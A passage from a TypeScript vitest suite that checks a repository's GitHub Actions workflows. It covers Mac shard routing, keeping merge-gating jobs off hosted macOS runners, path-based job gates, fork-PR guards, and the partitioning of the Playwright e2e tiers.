      const expr = "needs.changes.outputs.revalidate == 'true' && needs.changes.outputs.backend == 'true' || needs.changes.outputs.orchestrator == 'true'"
      expect(evalJobIf(expr, { revalidate: 'false', backend: 'true', orchestrator: 'true' })).toBe(true)
      expect(evalJobIf(expr, { revalidate: 'false', backend: 'true', orchestrator: 'false' })).toBe(false)
      expect(evalJobIf(expr, { revalidate: 'true', backend: 'true', orchestrator: 'false' })).toBe(true)
      // and parenthesised grouping, which is what `e2e` actually uses
      const grouped = "needs.changes.outputs.revalidate == 'true' && (needs.changes.outputs.desktop == 'true' || needs.changes.outputs.backend == 'true')"
      expect(evalJobIf(grouped, { revalidate: 'false', desktop: 'true', backend: 'true' })).toBe(false)
      expect(evalJobIf(grouped, { revalidate: 'true', desktop: 'false', backend: 'true' })).toBe(true)
      expect(evalJobIf(grouped, { revalidate: 'true', desktop: 'false', backend: 'false' })).toBe(false)
    })

    /**
   * #1428 routes some ui shards to the self-hosted Mac and the rest to GitHub.
   * WHICH classes land in a given shard is decided by `ui-tests.py shard`,
   * which packs by cost from ci-timings.json — so the routing is positional and
   * a timings change silently re-targets it.
   *
   * It already did. #1428's own comment justified sending shard 3 to the Mac
   * because SecurityUITests' PIN test takes 313s on a hosted runner, while
   * SecurityUITests actually sat in shard 2, which goes to GitHub. The routing
   * never did what it claimed, and ShiftFlowUITests then failed 3 of 3 merge
   * groups on hosted shards, blocking every iOS-touching PR.
   *
   * `--mac-shards` fixes that by confining ci-mac-shards.txt's classes to the
   * routed indices. These rails hold the two halves together: the indices
   * passed to the packer must be exactly the matrix entries routed to the Mac.
   * Changing one without the other is the silent mismatch this prevents.
   */
  describe('Mac-pinned classes land only on Mac-routed shards (#1428, #1424)', () => {
    const iosYaml = () => readFileSync(join(process.cwd(), '.github', 'workflows', 'ios-e2e.yml'), 'utf8')

    /** The shard indices the `ui` matrix routes to the self-hosted Mac. */
    function macShardsFromMatrix(): number[] {
      const m = iosYaml().match(/inputs\.tier == 'smoke'\s*\n\s*&& '(.+?)'\s*\n\s*\|\| '(.+?)'/s)
      if (m === null) throw new Error('could not find the ui matrix include expression')
      return (JSON.parse(m[2] as string) as Array<{ shard: number; host: string }>)
        .filter((e) => e.host === 'mac').map((e) => e.shard).sort((a, b) => a - b)
    }

    /** The indices actually handed to `ui-tests.py shard`. */
    function macShardsPassedToPacker(): number[] {
      const m = iosYaml().match(/--mac-shards ([0-9,]+)/)
      if (m === null) throw new Error('ios-e2e.yml does not pass --mac-shards to ui-tests.py')
      return (m[1] as string).split(',').map(Number).sort((a, b) => a - b)
    }

    it('the indices passed to the packer are exactly the matrix entries routed to the Mac', () => {
      expect(macShardsPassedToPacker()).toEqual(macShardsFromMatrix())
    })

    it('ci-mac-shards.txt names at least one class, each with its evidence', () => {
      const text = readFileSync(join(process.cwd(), 'apps', 'ios', 'Tests', 'UI', 'ci-mac-shards.txt'), 'utf8')
      const entries = text.split('\n').map((l) => l.trim()).filter((l) => l && !l.startsWith('#'))
      expect(entries.length, 'an empty pin list silently returns every class to hosted runners').toBeGreaterThan(0)
      for (const e of entries) {
        expect(e, `"${e}" must carry a comment giving the measured evidence`).toMatch(/\S\s+#\s+\S/)
      }
    })

    it('every pinned class is actually selected by the packer onto a Mac shard', () => {
      const macShards = macShardsFromMatrix()
      const text = readFileSync(join(process.cwd(), 'apps', 'ios', 'Tests', 'UI', 'ci-mac-shards.txt'), 'utf8')
      const pinned = text.split('\n').map((l) => l.trim()).filter((l) => l && !l.startsWith('#'))
        .map((l) => (l.split('#')[0] as string).trim())
      const onMac = new Set<string>()
      for (const i of macShards) {
        const out = execFileSync('python3', [
          join(process.cwd(), 'apps', 'ios', 'scripts', 'ui-tests.py'),
          'shard', '--index', String(i), '--total', '4', '--mac-shards', macShards.join(','),
        ], { encoding: 'utf8' })
        for (const line of out.split('\n')) {
          const cls = line.trim().split('/').pop()
          if (cls) onMac.add(cls)
        }
      }
      for (const cls of pinned) {
        expect(onMac.has(cls), `${cls} is pinned to the Mac but the packer did not place it on shards ${macShards}`).toBe(true)
      }
    })
  })

  /**
   * ios-e2e must not depend on the GitHub-hosted macOS pool (merge group
   * 43208716793). `ui (1)` and `ui (2)` were routed to `macos-15`, never got a
   * runner (runner_name="", steps=0) and were abandoned after ~15 minutes, while
   * `ui (0)` and `ui (3)` — queued for the self-hosted Macs at the same second —
   * waited 28 minutes and passed. `ci-status` read "ios-e2e(abandoned) produced
   * NO VERDICT" and ejected four innocent PRs. These two rails pin ios-e2e.yml's
   * own matrix shape; the repo-wide rail below is what covers every runs-on.
   */
  describe('ios-e2e depends only on the self-hosted Macs, which queue rather than abandon', () => {
    const iosYaml = () => readFileSync(join(process.cwd(), '.github', 'workflows', 'ios-e2e.yml'), 'utf8')

    /** Every `host` the build and ui matrices can produce, in both tiers. */
    function matrixHosts(): string[] {
      const text = iosYaml()
      const hosts: string[] = []
      for (const m of text.matchAll(/^\s+host: (\[.*\]|\S+)\s*$/gm)) hosts.push(m[1] as string)
      const include = text.match(/inputs\.tier == 'smoke'\s*\n\s*&& '(.+?)'\s*\n\s*\|\| '(.+?)'/s)
      if (include === null) throw new Error('could not find the ui matrix include expression')
      for (const raw of [include[1], include[2]]) {
        for (const e of JSON.parse(raw as string) as Array<{ host: string }>) hosts.push(e.host)
      }
      return hosts
    }

    it('names no hosted host in either matrix, in either tier', () => {
      const hosts = matrixHosts().join(' ')
      expect(hosts, 'a shard routed to a hosted runner is abandoned whenever GitHub\'s arm64 macOS pool is out of capacity — our own cap need not be spent (#3495)').not.toMatch(/hosted/)
      expect(matrixHosts().length, 'the host scan found nothing, so this rail proves nothing').toBeGreaterThanOrEqual(4)
    })

    it('runs the full tier on more shards than there are runners, all of them Mac shards', () => {
      const full = (iosYaml().match(/\|\| '(\[\{"shard".+?\])'\)\) \}\}/s)?.[1]) as string
      const entries = JSON.parse(full) as Array<{ shard: number; host: string }>
      expect(entries.map((e) => e.shard).sort()).toEqual([0, 1, 2, 3])
      expect(entries.every((e) => e.host === 'mac')).toBe(true)
    })
  })

  /**
   * #2544 — the same class, in every workflow. #2748's rail above read
   * ios-e2e.yml alone, and it passed while PR #2749 was BLOCKED by ci.yml's
   * `ios-compile-check` on `macos-15`: job 131373494457, labels `macos-15`,
   * created 17:45:59, cancelled 18:02:04, runner_name="", 0 steps, and
   * `ci-status`: "ios-compile-check(abandoned) produced NO VERDICT". A guard
   * narrower than the class it protects against reports safety it does not
   * provide, so this one resolves `runs-on` for EVERY job in EVERY workflow
   * (workflow-runners.ts) — literal, label list, matrix, fromJSON, expression —
   * and refuses any job it cannot resolve.
   *
   * A job may stay on a hosted macOS image only if it is listed here with the
   * reason it needs one, AND it provably cannot gate a merge: no merge-gating
   * trigger reaches it and no required check's verdict depends on it. Then an
   * abandonment is a cancelled release or scheduled run, loud in its own
   * workflow, and never a silent NO VERDICT on ci-status.
   */
  describe('no job that can gate a merge can land on a GitHub-hosted macOS image (#2544)', () => {
    const HOSTED_MACOS_ALLOWED: Record<string, string> = {
      'tauri-release.yml:build':
        'imports the Apple signing certificate into a temporary keychain and makes it the default keychain; on the shared, persistent Macs that would swap the keychain under a running ios-e2e job and leave Developer ID material on a host that executes merge-queue code from every PR',
      'mobile-release.yml:build-ios':
        'creates build.keychain, imports the iOS distribution certificate and sets it as the default keychain — the same objection as tauri-release.yml:build',
      'codeql.yml:analyze-swift':
        'a capacity decision, not a technical one: a 45-90 minute traced build that would hold one of the only two runners that gate every iOS merge; staged and non-required, it runs on schedule/workflow_dispatch only',
    }
    /** The jobs that carry a required status check (ruleset on main: ci-status, CodeQL, gitleaks, fleet/verify, fleet/review). */
    const REQUIRED_CARRIERS: Array<[file: string, job: string, name: string]> = [
      ['ci.yml', 'ci-status', 'ci-status'],
      ['codeql.yml', 'codeql', 'CodeQL'],
    ]
    const workflows = loadRunnerWorkflows()
    const all = resolveAll(workflows)

    it('resolves runs-on for every job in every workflow, and refuses to guess at any it cannot', () => {
      expect(all.length, 'the scan found too few jobs, so this rail proves nothing').toBeGreaterThanOrEqual(50)
      expect(all.filter((j) => j.unresolved !== undefined).map((j) => `${j.where}: ${j.unresolved}`)).toEqual([])
      // Non-vacuous: the scan must see the Mac jobs, including the two this
      // rail was written for, through a literal list AND through a matrix.
      const onMacs = all.filter((j) => j.placements.some(asksForSelfHostedMac)).map((j) => j.where)
      expect(onMacs).toEqual(expect.arrayContaining([
        'ci.yml:ios-build-test', 'ci.yml:ios-compile-check', 'ios-e2e.yml:build', 'ios-e2e.yml:ui', 'desktop-voice.yml:artifacts',
      ]))
    })

    it('every job that can resolve to a hosted macOS image is allowlisted with a reason, and no allowlist entry is stale', () => {
      const hosted = all.filter((j) => j.placements.some((p) => p.kind === 'hosted-macos'))
      const offenders = hosted.filter((j) => !(j.where in HOSTED_MACOS_ALLOWED)).map((j) =>
        `${j.where} -> ${j.placements.filter((p) => p.kind === 'hosted-macos').map((p) => (p as { image: string }).image).join(',')}`)
      expect(offenders, 'route it to [self-hosted, macOS, ARM64, ios-e2e] so it WAITS instead of being abandoned after ~15 min').toEqual([])
      for (const where of Object.keys(HOSTED_MACOS_ALLOWED)) {
        expect(hosted.map((j) => j.where), `${where} is allowlisted but no longer runs on hosted macOS — remove the exemption`).toContain(where)
      }
    })

    it('no allowlisted hosted-macOS job runs under a merge-gating event', () => {
      for (const where of Object.keys(HOSTED_MACOS_ALLOWED)) {
        const [file, job] = where.split(':') as [string, string]
        expect(jobMergeGatingEvents(file, job, workflows), `${where} can run under a merge-gating event, so its abandonment is a NO VERDICT on a PR or merge group`).toEqual([])
      }
    })

    it('no required check depends on a hosted-macOS job, through needs or a called workflow', () => {
      const hosted = new Set(all.filter((j) => j.placements.some((p) => p.kind === 'hosted-macos')).map((j) => j.where))
      for (const [file, job, name] of REQUIRED_CARRIERS) {
        const carrier = workflows.get(file)?.jobs?.[job]
        expect(carrier, `${file}:${job} is gone — this rail would check nothing`).toBeDefined()
        expect(carrier?.name ?? job).toBe(name)
        const closure = needsClosure(file, job, workflows)
        // ios-e2e.yml reached via ci.yml's `uses:` — proves the expansion works.
        if (file === 'ci.yml') expect(closure.has('ios-e2e.yml:ui'), 'the closure did not expand the called workflow').toBe(true)
        expect([...closure].filter((w) => hosted.has(w)), `${name} would read an abandoned hosted job as NO VERDICT`).toEqual([])
      }
    })

    it('every self-hosted macOS job requests only labels the two registered Macs carry', () => {
      for (const j of all) {
        for (const p of j.placements.filter(asksForSelfHostedMac)) {
          expect(isSchedulableOnMacs(p), `${j.where} asks for ${JSON.stringify((p as { labels: string[] }).labels)}; the self-hosted Macs carry only ${MAC_RUNNER_LABELS.join(',')} — it would wait forever`).toBe(true)
        }
      }
    })

    it('every job that can land on the Macs refuses a fork PR as its literal first step', () => {
      for (const j of all.filter((x) => x.placements.some(asksForSelfHostedMac))) {
        expect(firstStepIsForkGuard(workflows.get(j.file)?.jobs?.[j.job]), `${j.where} runs on a machine the operator owns without the fork-PR guard first`).toBe(true)
      }
    })

    it('the resolver sees through every runs-on shape a hosted image can hide in', () => {
      const r = (job: RawJob) => resolveJob('x.yml', 'j', job).placements.filter((p) => p.kind === 'hosted-macos')
      expect(r({ 'runs-on': 'macos-15' })).toHaveLength(1)
      expect(r({ 'runs-on': ['macos-14-large'] })).toHaveLength(1)
      expect(r({ 'runs-on': { group: 'g', labels: 'macos-latest' } })).toHaveLength(1)
      expect(r({ 'runs-on': '${{ matrix.os }}', strategy: { matrix: { os: ['ubuntu-latest', 'macos-15'] } } })).toHaveLength(1)
      expect(r({ 'runs-on': '${{ matrix.os }}', strategy: { matrix: { include: [{ os: 'macos-latest' }] } } })).toHaveLength(1)
      expect(r({ 'runs-on': '${{ matrix.os }}', strategy: { matrix: { include: `\${{ fromJSON('[{"os":"macos-15"}]') }}` } } })).toHaveLength(1)
      expect(r({ 'runs-on': "${{ matrix.host == 'mac' && fromJSON('[\"self-hosted\",\"macOS\"]') || 'macos-15' }}", strategy: { matrix: { host: ['mac'] } } })).toHaveLength(1)
      expect(r({ 'runs-on': "${{ inputs.fast && 'ubuntu-latest' || 'macos-15' }}" })).toHaveLength(1)
      // GitHub's Xcode-named images (GA 2026-10-15) are the same hosted arm64
      // macOS pool under a name that does not start with `macos-` (#3495).
      expect(r({ 'runs-on': 'xcode-27' }), 'xcode-27 is a hosted macOS image').toHaveLength(1)
      expect(r({ 'runs-on': ['xcode-27-xlarge'] }), 'xcode-27-xlarge is a hosted macOS image').toHaveLength(1)
      expect(r({ 'runs-on': "${{ matrix.host == 'mac' && fromJSON('[\"self-hosted\",\"macOS\"]') || 'xcode-27' }}", strategy: { matrix: { host: ['mac'] } } })).toHaveLength(1)
      expect(r({ 'runs-on': [ 'self-hosted', 'macOS', 'ARM64', 'ios-e2e' ] })).toHaveLength(0)
      expect(resolveJob('x.yml', 'j', { 'runs-on': '${{ inputs.runner }}' }).unresolved, 'an unresolvable runs-on must be refused, not passed').toBeDefined()
    })
  })

  it('evalJobIf still refuses to guess at a condition outside its grammar', () => {
      expect(() => evalJobIf("github.ref == 'refs/heads/main'", {})).toThrow(/must not guess/)
      expect(() => evalJobIf("!cancelled() && needs.changes.outputs.ios == 'true'", {})).toThrow(/must not guess/)
    })
  })

  /**
   * Round 2 of #664's own review (fleet/review on PR #862): "the new path
   * map omits inputs that decide real checks." The scenario table above
   * only exercises three specific diffs — a path could be missing from the
   * map and still pass every scenario there, as long as none of the three
   * happened to touch it. This rail is narrower and more direct: for every
   * (job, file) pair below, that exact file is the ONLY change, and the
   * job must run. Each pair names a file a real PR would plausibly touch on
   * its own — a migration, a BDD feature, a step definition, the server
   * entry point, the Playwright config, the shared bootstrap action — and
   * pins it to the job whose verdict it can silently invalidate if skipped.
   * Removing any one of these paths from its regex in
   * detect-changed-platforms.sh makes the corresponding row fail.
   */
  it.each([
    ['migration-drift', 'drizzle.config.ts'],
    ['migration-drift', 'drizzle/migrations/0001_add_foo/migration.sql'],
    ['backend-bdd', 'drizzle.config.ts'],
    ['backend-bdd', 'tests/steps/backend/foo.steps.ts'],
    ['backend-bdd', 'packages/test-specs/features/security/foo.feature'],
    ['backend-bdd', 'src/server/index.ts'],
    ['backend-bdd', '.github/actions/bootstrap-backend/action.yml'],
    ['e2e', 'playwright.config.ts'],
    ['e2e', 'packages/test-specs/features/security/foo.feature'],
    ['e2e', 'src/server/index.ts'],
    ['android-e2e', 'packages/test-specs/features/platform/mobile/foo.feature'],
    ['android-e2e', '.github/actions/bootstrap-backend/action.yml'],
  ])('"%s" runs when its own input "%s" changes alone', (job, file) => {
    const outputs = classify([file])
    const runs = evalJobIf(jobLevelIf(jobBlock(ciYaml(), job)), outputs)
    expect(runs, `expected "${job}" to RUN when only "${file}" changes; outputs=${JSON.stringify(outputs)}`).toBe(true)
  })

  /**
   * #1170: the NEGATIVE direction. The rails above prove a job runs when its
   * own input changes; nothing proved a job does NOT run when only something it
   * cannot observe changes. That gap let DESKTOP_RE's blanket `tests/` prefix
   * send every orchestrator-only PR through four `e2e` shards and E2E (Linux)
   * — five Docker Compose stacks for a change no Playwright project loads.
   *
   * Every job gated on `desktop`, all three now in ci.yml: `e2e`
   * (bootstrap + bdd projects, sharded x4), `desktop-e2e` (bootstrap +
   * chromium projects, reported as `E2E (Linux)`) and `desktop-unit`. The two
   * e2e tiers also run on `backend`: they drive the app against a PR-built
   * server. `desktop-e2e` arrived here from the standalone desktop-e2e.yml
   * workflow, which this file's gate-equality rail below used to compare
   * across two files and now pins inside one.
   */
  const DESKTOP_GATED: Array<[string, string]> = [
    ['ci.yml', 'e2e'],
    ['ci.yml', 'desktop-e2e'],
    ['ci.yml', 'desktop-unit'],
  ]

  /** The flags a workflow's `changes` job actually exports, or `undefined`
   *  for a workflow that has no `changes` job at all (ios-e2e.yml, since
   *  #1420/#1428 removed its own filter). A job can only observe the
   *  declared flags: `needs.changes.outputs.<flag>` for any other flag is ''
   *  at runtime, even when the script printed `<flag>=true`. */
  function declaredOutputs(text: string): Set<string> | undefined {
    if (!/\n {2}changes:\n/.test(text)) return undefined
    const block = jobBlock(text, 'changes')
    const outputsBlock = block.match(/\n {4}outputs:\n((?: {6}.*\n| *#.*\n)+)/)?.[1] ?? ''
    return new Set([...outputsBlock.matchAll(/^ {6}([a-z_]+):/gm)].map((m) => m[1] as string))
  }

  /** Evaluates `job` in `file` the way Actions does: against only the flags
   *  that workflow's `changes` job declares, not everything the script printed. */
  function runsIn(file: string, job: string, outputs: Record<string, string>): boolean {
    const text = workflowText(file)
    const declared = declaredOutputs(text)
    if (declared === undefined) throw new Error(`${file} has no "changes" job — runsIn cannot model its gate`)
    const visible = Object.fromEntries(Object.entries(outputs).filter(([k]) => declared.has(k)))
    return evalJobIf(jobLevelIf(jobBlock(text, job)), visible)
  }

  it.each([
    ['tests/orchestrator/guards.test.ts'],
    ['tests/live/telephony.spec.ts'],
    ['tests/load/burst.js'],
    ['tests/iso-builder/build-iso.bats'],
    ['tests/eslint/no-inline-api-shape.test.ts'],
  ])('"%s" alone runs no desktop-gated job — no Playwright project or desktop-unit loads it', (file) => {
    const outputs = classify([file])
    for (const [wf, job] of DESKTOP_GATED) {
      expect(runsIn(wf, job, outputs), `${wf} "${job}" ran for ${file}; outputs=${JSON.stringify(outputs)}`).toBe(false)
    }
  })

  // The other half of the same carve-out: DESKTOP_EXCLUDE_RE is an exclude
  // list precisely so it cannot swallow real e2e input. Widening it to all of
  // tests/, or to any of these, must fail here.
  it.each([
    ['tests/steps/fixtures.ts'],
    ['tests/steps/auth/login.steps.ts'],
    ['tests/mocks/tauri-core.ts'],
    ['tests/pages/index.ts'],
    ['tests/fixtures/auth.ts'],
    ['tests/helpers/relay-capture.ts'],
    ['tests/e2e/recovery-group.spec.ts'],
    ['tests/smoke.spec.ts'],
    ['tests/bootstrap.spec.ts'],
    ['tests/global-setup.ts'],
    ['tests/desktop/specs/launch.wdio.ts'],
  ])('"%s" alone still runs every desktop-gated job', (file) => {
    const outputs = classify([file])
    for (const [wf, job] of DESKTOP_GATED) {
      expect(runsIn(wf, job, outputs), `${wf} "${job}" skipped for ${file}; outputs=${JSON.stringify(outputs)}`).toBe(true)
    }
  })

  /**
   * The script's own comment names the evidence for each carved-out directory.
   * This makes that evidence load-bearing: a directory stays excluded only while
   * Playwright's chromium project ignores every spec/test file in it, no path in
   * playwright.config.ts points into it, and nothing an e2e run loads imports
   * from it. Change any of those and this fails, rather than the exclusion
   * silently hiding a directory that became e2e.
   */
  it('every directory DESKTOP_EXCLUDE_RE carves out of tests/ is one no Playwright project collects and no e2e code imports', () => {
    const listed = readFileSync(SCRIPT_PATH, 'utf8').match(/^DESKTOP_EXCLUDE_RE='\^tests\/\(([a-z0-9|-]+)\)\/'$/m)?.[1]
    expect(listed, 'DESKTOP_EXCLUDE_RE is no longer a single ^tests/(a|b|…)/ alternation — this rail cannot read it').toBeDefined()
    const prefixes = (listed as string).split('|').map((d) => `tests/${d}/`)

    const pw = readFileSync(join(process.cwd(), 'playwright.config.ts'), 'utf8')
    const chromiumIgnore = pw.match(/name: "chromium",[\s\S]*?testIgnore: \[([^\]]*)\]/)?.[1]
    expect(chromiumIgnore, 'playwright.config.ts has no chromium testIgnore to check against').toBeDefined()
    const ignored = [...(chromiumIgnore as string).matchAll(/"([^"]+)"/g)].map((m) => m[1] as string)
    // Step globs, feature roots, globalSetup — every tests/ path the config loads.
    const configPaths = [...pw.matchAll(/["'`](?:\.\/)?(tests\/[^"'`]*)["'`]/g)].map((m) => m[1] as string)
    expect(configPaths.length, 'found no tests/ paths in playwright.config.ts — this rail would pass vacuously').toBeGreaterThan(0)

    const files = trackedFiles()
    for (const prefix of prefixes) {
      const dir = prefix.slice('tests/'.length, -1)
      const under = files.filter((f) => f.startsWith(prefix))
      expect(under.length, `${prefix} tracks no files — a stale exclusion; drop it from DESKTOP_EXCLUDE_RE`).toBeGreaterThan(0)
      // Playwright's default testMatch, which the chromium project keeps.
      for (const f of under.filter((x) => /\.(spec|test)\.[cm]?[jt]sx?$/.test(x))) {
        const isIgnored = ignored.includes(`**/${dir}/**`) || (/\.test\.ts$/.test(f) && ignored.includes('**/*.test.ts'))
        expect(isIgnored, `${f} is collected by Playwright's chromium project (E2E (Linux)) — ${prefix} is e2e and must not be excluded`).toBe(true)
      }
      for (const p of configPaths) {
        expect(p.startsWith(prefix), `playwright.config.ts loads "${p}" — ${prefix} is e2e and must not be excluded`).toBe(false)
      }
    }

    // What an e2e run loads: the rest of tests/, the app under test, and the
    // configs that assemble them (vite.config.ts aliases tests/mocks/ in).
    const e2eSources = files
      .filter((f) => /\.(ts|tsx|js|mjs)$/.test(f) && (f.startsWith('tests/') || f.startsWith('src/')))
      .filter((f) => !prefixes.some((p) => f.startsWith(p)))
      .concat(['playwright.config.ts', 'vite.config.ts'])
    expect(e2eSources.length).toBeGreaterThan(100)
    for (const src of e2eSources) {
      const text = readFileSync(join(process.cwd(), src), 'utf8')
      const specifiers = [...text.matchAll(/(?:from\s+|import\s*\(\s*|require\s*\(\s*)["'`]([^"'`]+)["'`]/g)].map((m) => m[1] as string)
      for (const spec of specifiers) {
        const target = spec.startsWith('.') ? posix.normalize(posix.join(posix.dirname(src), spec)) : spec
        for (const prefix of prefixes) {
          expect(`${target}/`.startsWith(prefix), `${src} imports "${spec}" from ${prefix} — an e2e run loads it`).toBe(false)
        }
      }
      for (const prefix of prefixes) {
        expect(new RegExp(`["'\`](?:\\./)?${prefix}`).test(text), `${src} names a path under ${prefix} — an e2e run loads it`).toBe(false)
      }
    }
  })

  // vitest files map to the one job that loads them, not to SHARED_DEPS_RE's
  // whole matrix. Derived from ci.yml, not listed here: whatever config a job
  // passes to `--config`, and whatever that config lists in `setupFiles`, must
  // run that job when changed alone — and must not run a platform that never
  // loads a vitest file.
  it('every vitest config a ci.yml job runs, and each of its setupFiles, runs that job when changed alone — and no iOS/Android-build/crypto job', () => {
    const yaml = ciYaml()
    const pkgScripts: Record<string, string> =
      JSON.parse(readFileSync(join(process.cwd(), 'package.json'), 'utf8')).scripts ?? {}

    // A job need not spell `--config` out on the command line.
    // `backend-integration` runs `bun scripts/test-worker-integration.ts`, which
    // passes the config as separate argv entries so it can assert afterwards that
    // the suite actually ran (#1167). So a job's configs are resolved from three
    // places: the literal flag, any scripts/ file the job EXECUTES, and any
    // `bun run <script>` resolved through package.json (which may itself name a
    // scripts/ file). Without this the rail goes blind precisely when a job stops
    // naming the flag inline.
    const configsNamedIn = (text: string): string[] =>
      [...stripComments(text).matchAll(/(vitest\.[a-z0-9-]+\.config\.ts)/g)].map((m) => m[1] as string)

    const configsInScriptsNamedBy = (text: string): string[] => {
      const out: string[] = []
      for (const m of text.matchAll(/(scripts\/[A-Za-z0-9._/-]+\.(?:ts|sh))/g)) {
        const file = join(process.cwd(), m[1] as string)
        if (existsSync(file)) out.push(...configsNamedIn(readFileSync(file, 'utf8')))
      }
      return out
    }

    // Comment lines are stripped before matching, in the workflow AND in any
    // script it runs. A comment that merely DESCRIBES the command
    // ("# Runs `vitest run --config vitest.x.config.ts`") otherwise satisfies
    // this rail on its own: replacing the real step with `run: echo skipped`
    // left the pin green, which is the same class of false-green the rail
    // exists to prevent.
    const stripComments = (text: string): string =>
      text.split('\n').filter((l) => !/^\s*#/.test(l)).join('\n')

    const bound: Array<[string, string]> = []
    for (const job of ALL_GATED_JOBS) {
      const block = stripComments(jobBlock(yaml, job))
      const seen = new Set<string>()
      for (const m of block.matchAll(/--config\s+(vitest\.[a-z0-9-]+\.config\.ts)/g)) seen.add(m[1] as string)
      for (const c of configsInScriptsNamedBy(block)) seen.add(c)
      for (const m of block.matchAll(/bun run ([A-Za-z0-9:_-]+)/g)) {
        const cmd = pkgScripts[m[1] as string]
        if (!cmd) continue
        for (const c of configsNamedIn(cmd)) seen.add(c)
        for (const c of configsInScriptsNamedBy(cmd)) seen.add(c)
      }
      for (const c of seen) bound.push([job, c])
    }
    // Pinned so a renamed job or a moved step cannot make the loop vacuous.
    expect(bound).toEqual(expect.arrayContaining([
      ['backend-unit', 'vitest.unit.config.ts'],
      ['backend-unit', 'vitest.orchestrator.config.ts'],
      ['desktop-unit', 'vitest.desktop.config.ts'],
      ['backend-integration', 'vitest.integration.config.ts'],
    ]))
    for (const [job, config] of bound) {
      const setupList = readFileSync(join(process.cwd(), config), 'utf8').match(/setupFiles:\s*\[([^\]]*)\]/)?.[1] ?? ''
      const setups = [...setupList.matchAll(/["']([^"']+)["']/g)].map((m) => (m[1] as string).replace(/^\.\//, ''))
      for (const file of [config, ...setups]) {
        const outputs = classify([file])
        expect(evalJobIf(jobLevelIf(jobBlock(yaml, job)), outputs),
          `"${job}" loads ${file} but does not run when it changes alone; outputs=${JSON.stringify(outputs)}`).toBe(true)
        for (const other of ['ios-build-test', 'android-build-test', 'crypto-tests']) {
          expect(evalJobIf(jobLevelIf(jobBlock(yaml, other)), outputs),
            `"${other}" never loads ${file} but runs when it changes alone; outputs=${JSON.stringify(outputs)}`).toBe(false)
        }
        const androidSmoke = evalJobIf(jobLevelIf(jobBlock(yaml, 'android-e2e')), outputs)
        expect(androidSmoke).toBe(outputs['android_tier'] === 'smoke')
        if (androidSmoke) expect(outputs['android_tier']).toBe('smoke')
      }
    }
  })

  it.each([['vitest.newsuite.config.ts'], ['vitest.newsuite.setup.ts']])(
    'an unrecognised vitest file "%s" still runs every platform — the carve-out is a named list, never a prefix',
    (file) => {
      const outputs = classify([file])
      for (const flag of ['ios', 'android', 'desktop', 'backend', 'crypto']) {
        expect(outputs[flag], `${flag} for ${file}; outputs=${JSON.stringify(outputs)}`).toBe('true')
      }
    },
  )

  // ci-status reads `skipped` as success, so crypto-tests vanishing from a diff
  // that set the crypto flag would stay green. platform-suite-coverage is the
  // job that turns that skip fatal (#1941, #1954) — but only if it can SEE the
  // result, which needs both the `needs` edge and the check.
  it('platform-suite-coverage needs crypto-tests and fails when it is skipped with the crypto flag set', () => {
    const block = jobBlock(ciYaml(), 'platform-suite-coverage')
    expect(block).toMatch(/needs:\s*\[[^\]]*\bcrypto-tests\b[^\]]*\]/)
    expect(block).toContain('CRYPTO: ${{ needs.changes.outputs.crypto }}')
    expect(block).toContain('R_CRYPTO: ${{ needs.crypto-tests.result }}')
    expect(block).toContain('if [ "$CRYPTO" = "true" ] && [ "$R_CRYPTO" = "skipped" ]; then gap="$gap crypto-tests"; fi')
  })

  // The two e2e tiers both run Playwright against a backend built from the PR
  // (`bootstrap-backend` runs `up --build`) and both are heavy, so they carry
  // ONE gate between them. They used to live in two workflows under two
  // different gates: `e2e` here gained the `revalidate` term and became
  // queue-only, while `E2E (Linux)` sat in desktop-e2e.yml gated on `desktop`
  // alone and ran on every desktop-touching PR. Nothing could see the drift,
  // because nothing compared the two files. `desktop-e2e` is now that job, in
  // this file, and this pins the gates character-identical in both
  // directions: dropping `revalidate` from either, dropping either path term,
  // or deleting an `if:` outright must fail here.
  const E2E_GATE = "needs.changes.outputs.revalidate == 'true' && (needs.changes.outputs.desktop == 'true' || needs.changes.outputs.backend == 'true' || needs.changes.outputs.desktop_forced_full == 'true')"

  it.each([['e2e'], ['desktop-e2e']])('ci.yml "%s" carries exactly the shared e2e gate — changing either term must fail this test', (job) => {
    expect(jobLevelIf(jobBlock(ciYaml(), job))).toBe(E2E_GATE)
  })

  it('both e2e tiers are governed by the same gate, and no e2e tier runs on pull_request', () => {
    expect(jobLevelIf(jobBlock(ciYaml(), 'desktop-e2e'))).toBe(jobLevelIf(jobBlock(ciYaml(), 'e2e')))
    // The property the `revalidate` term exists for, asserted rather than
    // read off the text: on a `pull_request` event neither tier runs, even
    // with every path flag on.
    const everyPath = { revalidate: 'false', desktop: 'true', backend: 'true' }
    for (const job of ['e2e', 'desktop-e2e']) {
      expect(evalJobIf(jobLevelIf(jobBlock(ciYaml(), job)), everyPath), `${job} runs on pull_request`).toBe(false)
    }
  })

  // The consolidation's failure mode is losing a surface while calling the
  // job "moved". These two tiers partition the Playwright projects: `e2e`
  // runs bdd sharded x4, `desktop-e2e` runs chromium in one job. Neither
  // covers the other's specs, and `desktop-e2e` keeps the matrix it arrived
  // with — `os_label` included, so the check still reports as `E2E (Linux)`
  // and re-adding an OS is an added row rather than a rewritten job.
  it('the two e2e tiers still partition the Playwright projects, with the shard count and the OS matrix intact', () => {
    const e2e = jobBlock(ciYaml(), 'e2e')
    const chromium = jobBlock(ciYaml(), 'desktop-e2e')

    expect(e2e, '`e2e` must still run the bdd projects, sharded').toContain('--project=bootstrap --project=bdd --shard=${{ matrix.shard }}/${{ strategy.job-total }}')
    expect(e2e.match(/\n {8}shard: \[([0-9, ]+)\]/)?.[1], '`e2e` shard count changed').toBe('1, 2, 3, 4')
    expect(e2e, '`e2e` must not absorb the chromium project').not.toContain('--project=chromium')

    expect(chromium, '`desktop-e2e` must still run the chromium project').toContain('--project=bootstrap --project=chromium')
    expect(chromium, '`desktop-e2e` must not absorb the bdd project').not.toContain('--project=bdd')

    // The matrix, by value: every os_label present must stay present.
    const labels = [...chromium.matchAll(/^ {12}os_label: (.+)$/gm)].map((m) => (m[1] as string).trim())
    expect(labels, 'an os_label disappeared from the desktop-e2e matrix — that is lost coverage, not a simplification').toEqual(['Linux'])
    expect(chromium, 'the check must keep reporting as `E2E (<os_label>)`').toContain('name: E2E (${{ matrix.os_label }})')
    expect(chromium.match(/\n {4}timeout-minutes: (.+)/)?.[1], '`desktop-e2e` timeout changed')
      .toBe("${{ needs.changes.outputs.desktop_tier == 'smoke' && 18 || 45 }}")

    // It consumes `build`'s artifact rather than building its own — the
    // second `build` job desktop-e2e.yml carried is gone, and the artifact
    // name both sides agree on is the contract.
    expect(jobBlock(ciYaml(), 'build')).toContain('name: app-build')
